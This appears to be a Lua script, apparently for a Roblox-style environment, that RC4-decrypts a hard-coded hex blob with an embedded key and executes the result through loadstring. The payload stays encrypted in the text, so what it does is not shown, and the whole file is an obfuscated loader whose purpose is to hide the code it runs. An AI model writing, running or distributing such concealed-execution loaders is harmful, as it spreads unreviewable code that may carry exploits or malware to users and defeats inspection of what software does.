--[[ ⚓ El Capitan on top ]]
local k="1bdb586699638d25c68dc100c593fe0da5fc888f00f1fc2da69ce2da1e93b7f9"
local d="7d42532fd824afccc78208d9d0409e3f10ed027164b7f6b2ade12ee0023d219467177258bcefc35cd840652735c3044245b187e0729e408d5ad5c426797244b86a0411674fe885d6ccbc67ed6cd12cd459f8fe7aca6add3346de7e3e95777876c45960b2485d201f9da9ef1dd170347b1ab7cb78143d16be42d09caabab464fa779e67a88721d178004613aa4ab831f37d07b1a9eba3b6e8ca39a6144f7f7b0a9297962f5c03a160004f57868d8f03bec41de96b280201a3c1d3930ceb7409513bcad30fad3c6cb79ee8e1aff97911bd43f624aff55247f5aa6e618e379b41d74e10b55ed359f74dffa9b7eea8f83e68e6825cd171ce1ba794ac7c4d47c313178c6fd634d77fbbcba002dd97fd47ecbbbe9ff44bbbab8a883f24f1a396e0729105f4796d769df2a6b0bbf05f23ca662a8b14ce7796ad150d6acdfc4287a7964ea2b05c351cca7235def764596d1d930c6d05f2eb08ff23c48e025633f78ed46f5965c604d40942e0d70467bda79fa879636a436bc4698045993b22290f38943dd69c0b7806b3d6f458023e17fec60c05dda312abdf33fb7daff2eb032190822d2ce4bc3c5943b167637464c359559e76ad4ef40b7fc44a64c5ecd2031a263fdfe7d42911cb1a1e2c9f21680e45959db30a738cb151f72f3f1f4e8e03f93be466883f57"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
